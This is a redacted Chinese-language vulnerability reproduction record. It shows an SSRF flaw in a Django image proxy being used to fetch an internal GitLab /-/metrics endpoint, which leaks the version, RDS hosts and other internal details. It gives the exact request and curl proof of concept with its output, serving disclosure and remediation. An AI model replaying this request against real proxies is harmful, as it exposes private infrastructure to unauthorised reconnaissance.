# 复现记录（已脱敏）

## 环境
- 出口：https://<TARGET>/cdn/images/<任意hash>/?url=<内网URL>（自研 Django 图片代理，匿名，回显上游响应体）
- 目标：http://gitlab.<cluster>.<env>.<brand>.pro/-/metrics（私有 ALB，公网不可直连）
- 宿主：macOS arm64 / curl 8.x，--noproxy '*' 直连

## 请求
GET /cdn/images/glr16028_-_metrics/?url=http%3A%2F%2Fgitlab.<DOMAIN>%2F-%2Fmetrics HTTP/1.1
Host: <TARGET>

curl -sS --noproxy '*' -G --data-urlencode 'url=http://gitlab.<DOMAIN>/-/metrics' \
  'https://<TARGET>/cdn/images/glr16028_-_metrics/' -o m.out \
  -w '%{http_code} %{size_download}\n'
# => 200 6805896

## 关键回显（脱敏）
$ grep -oE 'deployments\{[^}]*\}' m.out
deployments{revision="48423440144",version="19.5.1-ee"}

$ grep -E 'db_load_balancing_hosts' m.out
db_load_balancing_hosts{pid="puma_0"} 1
# 同族标签含 host="<REDACTED>.us-east-2.rds.amazonaws.com"

_content-type: text/plain; charset=utf-8（Prometheus exposition format）

## 对照
GET https://<TARGET>/cdn/images/glr16028_-_metrics/   （不带 url 参数）
# => 404 "Image not found"

⇒ 响应体由 url 参数驱动、来自内网 GitLab，非代理本地资源。

## 泄露内容分类
1. 版本锁定：deployments{version,revision} + gitlab_build_info 类指标
2. 内网资产：db_load_balancing_hosts（RDS 端点）、puma 进程标识、sidekiq/redis 相关目标
3. 应用结构：全量 route/controller 指标名（可还原 API 面）
4. CI 能力：gitlab_ci_pipeline_builder_scoped_variables_* 等指标族
5. 运行态：请求量/QPS/错误率/队列深度等实时数据（多次拉取持续增长，证明为实时非静态快照）

## 结论
GitLab /-/metrics 本应由 metrics_token 或 IP 白名单保护；此处对 VPC 内来源匿名开放，经 SSRF 后等效对公网开放。影响为版本锁定 + 内部基础设施信息泄露，不直接给出凭据。